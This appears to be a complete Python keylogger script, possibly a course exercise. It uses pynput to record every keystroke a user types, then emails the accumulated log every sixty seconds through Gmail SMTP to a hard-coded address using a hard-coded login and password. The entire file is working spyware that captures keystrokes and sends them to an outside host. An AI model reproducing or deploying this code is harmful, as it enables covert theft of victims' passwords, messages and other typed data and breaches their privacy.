from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

EMAIL_ORIGEM = "diokeylogger132@gmail.com"
EMIAL_DESTINO = "diokeylogger132@gmail.com"
SENHA_EMAIL = "1234"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados"
        msg['FROM'] = EMAIL_ORIGEM
        msg['TO'] = EMIAL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print ("Erro ao enviar email", e)
    
    log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += " "
        elif key == keyboard.Key.esc:
            log += " [ESC]"
        else:
            pass

enviar_email()

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
